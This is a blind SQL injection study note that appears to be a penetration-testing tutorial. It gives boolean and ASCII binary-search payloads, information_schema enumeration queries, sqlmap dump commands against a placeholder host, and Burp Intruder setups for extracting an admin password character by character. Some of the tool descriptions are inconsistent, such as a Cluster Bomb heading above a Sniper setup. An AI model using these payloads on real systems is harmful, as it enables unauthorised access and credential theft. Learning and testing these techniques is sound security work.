# Blind SQL Injections

## Discovering Blind SQL Injections

Blind SQL injection — the query executes but the result isn't reflected in the page. I can only infer data from whether the page responds normally or differently.

### Boolean-based detection

```sql
-- Normal condition — page should return normal result
?id=1 AND 1=1--

-- False condition — page should return empty/error
?id=1 AND 1=2--
```

If the two requests return different responses — boolean blind SQLi confirmed.

### Extracting data character by character

```sql
-- Is the first character of the database name 'd'?
?id=1 AND SUBSTRING(database(),1,1)='d'--
-- Normal response → yes
-- Empty/different response → no

-- Get the ASCII value range with binary search
?id=1 AND ASCII(SUBSTRING(database(),1,1))>100--    -- true
?id=1 AND ASCII(SUBSTRING(database(),1,1))>110--    -- true
?id=1 AND ASCII(SUBSTRING(database(),1,1))>115--    -- false
?id=1 AND ASCII(SUBSTRING(database(),1,1))>112--    -- true
?id=1 AND ASCII(SUBSTRING(database(),1,1))>113--    -- false
-- ASCII 113 = 'q' → wait, database() starts with 'q'?
-- Continue until exact value confirmed
```

This is tedious manually. SQLmap automates it entirely.

---

## Enumerating Table & Column Names

### Table names via blind SQLi

```sql
-- Check if 'users' table exists
?id=1 AND (SELECT COUNT(*) FROM information_schema.tables
  WHERE table_schema=database() AND table_name='users')>0--
-- Normal response → users table exists

-- Get first table name character by character
?id=1 AND SUBSTRING(
  (SELECT table_name FROM information_schema.tables
   WHERE table_schema=database() LIMIT 0,1),
  1,1)='u'--
```

### Column names

```sql
?id=1 AND (SELECT COUNT(*) FROM information_schema.columns
  WHERE table_name='users' AND column_name='password')>0--
-- Confirms 'password' column exists in 'users' table
```

### Automate with SQLmap

```bash
# Detect blind SQLi and enumerate databases
sqlmap -u "http://targetsite.com/page?id=1" --dbs --level=3 --risk=2

# Enumerate tables
sqlmap -u "http://targetsite.com/page?id=1" -D target_db --tables

# Dump specific table
sqlmap -u "http://targetsite.com/page?id=1" -D target_db -T users --dump
```

---

## Recovering Administrator Password With Burp Intruder

Burp Intruder can automate character-by-character extraction through boolean blind SQLi.

### Setup

```
1. Confirm boolean blind SQLi:
   True:  ?id=1 AND 1=1--  → 200 OK with content
   False: ?id=1 AND 1=2--  → 200 OK empty / different

2. Craft the extraction query:
   ?id=1 AND SUBSTRING((SELECT password FROM users WHERE username='admin'),§POS§,1)='§CHAR§'--

3. In Burp Intruder → Attack type: Pitchfork
   Position 1 (§POS§): Numbers 1 to 32 (password max length)
   Position 2 (§CHAR§): a-z, A-Z, 0-9, special chars

4. Run the attack

5. Filter results where response is "true" (normal response length)
   Each true result at position N reveals the Nth character of the password
```

### Faster: use Cluster Bomb with grep

```
Attack type: Sniper
Payload: all ASCII characters 32-127
Injection: ?id=1 AND ASCII(SUBSTRING((SELECT password FROM users LIMIT 0,1),1,1))=§PAYLOAD§--
Grep for the "true" response string in results
```

---

## Using the Cluster-Bomb Attack to Recover Passwords

Cluster Bomb tests all combinations of multiple payload lists — useful when I need to try every (position, character) combination.

### Setup for password extraction

```
Injection point:
?id=1 AND SUBSTRING((SELECT password FROM users WHERE id=1),§1§,1)='§2§'--

Position 1 (§1§): Numbers payload — 1,2,3...32
Position 2 (§2§): Brute Force payload — character set a-z0-9!@#...

Attack type: Cluster Bomb
→ Tests every combination of position and character
```

### Reading results

```
After attack:
- Sort by Response Length
- "True" responses (normal page) = that character at that position is correct
- Reconstruct password: char at pos 1, char at pos 2, etc.
```

This is slow but works when SQLmap is blocked or I need manual control. For large character sets and long passwords — use SQLmap instead.

---


_@kayShahbaaz (kayn0x)_
